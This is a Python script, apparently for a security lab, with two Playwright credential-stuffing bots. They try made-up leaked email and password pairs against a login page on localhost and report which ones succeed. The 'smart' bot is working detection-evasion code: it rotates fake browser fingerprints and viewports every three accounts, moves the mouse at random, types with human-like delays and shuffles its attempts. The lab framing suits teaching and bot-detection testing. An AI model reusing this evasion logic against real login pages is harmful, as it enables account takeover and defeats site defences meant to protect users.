"""Two credential-stuffing bots for this lab. They can only reach the site on this computer."""

import argparse
import random
import time

from playwright.sync_api import Browser, Page, sync_playwright

# Made-up "leaks" from another site. Diana used the same password here.
LEAKED = (
    ("anna@example.com", "sunshine1"),
    ("ivan@example.com", "qwerty12"),
    ("boris@example.com", "football7"),
    ("maria@example.com", "letmein99"),
    ("diana@example.com", "diana-demo-1"),
    ("emil@example.com", "dragon2020"),
)
LONGER_LEAK = LEAKED + tuple(
    (f"{name}@example.net", f"{name}{year}")
    for name, year in (("petar", 88), ("elena", 91), ("nikola", 79), ("sofia", 95), ("martin", 83), ("raya", 90))
)

# What the smart bot pretends to be. It changes the device after three accounts.
WINDOWS = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/161.0.0.0 Safari/537.36"
MAC = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/161.0.0.0 Safari/537.36"
DEVICES = ((WINDOWS, 1920, 1080), (MAC, 1440, 900), (WINDOWS, 1366, 768), (MAC, 1728, 1117))
ACCOUNTS_PER_DEVICE = 3
TYPING_MS = (45, 130)


def site(port: int) -> str:
    """The only address the bots know: this computer."""
    if not isinstance(port, int):
        raise ValueError("port must be a number")
    return f"http://127.0.0.1:{port}"


def new_device(browser: Browser, number: int, port: int) -> Page:
    """Open the site as if from another computer."""
    agent, width, height = DEVICES[number % len(DEVICES)]
    size = {"width": width, "height": height}
    page = browser.new_context(user_agent=agent, viewport=size, screen=size).new_page()
    page.goto(site(port))
    return page


def fill_like_a_person(page: Page, email: str, password: str) -> None:
    """Move the mouse to each field and type one key at a time."""
    for field, text in (("[name=email]", email), ("[name=password]", password)):
        page.mouse.move(random.randint(200, 900), random.randint(150, 600), steps=random.randint(8, 25))
        page.click(field)
        page.fill(field, "")
        for letter in text:
            page.keyboard.type(letter)
            page.wait_for_timeout(random.uniform(*TYPING_MS))


def attack(port: int, pause: float, smart: bool = False) -> list[tuple[str, int]]:
    """Try every leaked pair once and return the site's answers."""
    pairs = list(LEAKED)
    if smart:
        pairs = list(LONGER_LEAK)
        random.shuffle(pairs)
    answers = []
    with sync_playwright() as p:
        browser = p.chromium.launch()
        page = new_device(browser, 0, port) if smart else browser.new_page()
        if not smart:
            page.goto(site(port))
        for i, (email, password) in enumerate(pairs):
            if smart and i and i % ACCOUNTS_PER_DEVICE == 0:
                page.context.close()
                page = new_device(browser, i // ACCOUNTS_PER_DEVICE, port)
            if smart:
                fill_like_a_person(page, email, password)
            else:
                page.fill("[name=email]", email)
                page.fill("[name=password]", password)
            with page.expect_response("**/login") as response:
                page.click("button")
            answers.append((email, response.value.status))
            time.sleep(pause * random.uniform(0.3, 1.7) if smart else pause)
        browser.close()
    return answers


def main() -> None:
    """Attack the running lab site and print what happened."""
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--smart", action="store_true", help="change devices and act like a person")
    parser.add_argument("--port", type=int, default=8765)
    parser.add_argument("--pause", type=float, default=1.0, help="seconds between attempts")
    options = parser.parse_args()
    meaning = {200: "LOGGED IN", 401: "wrong password", 403: "stopped"}
    for email, status in attack(options.port, options.pause, options.smart):
        print(f"{email:22}{meaning.get(status, status)}")


if __name__ == "__main__":
    main()
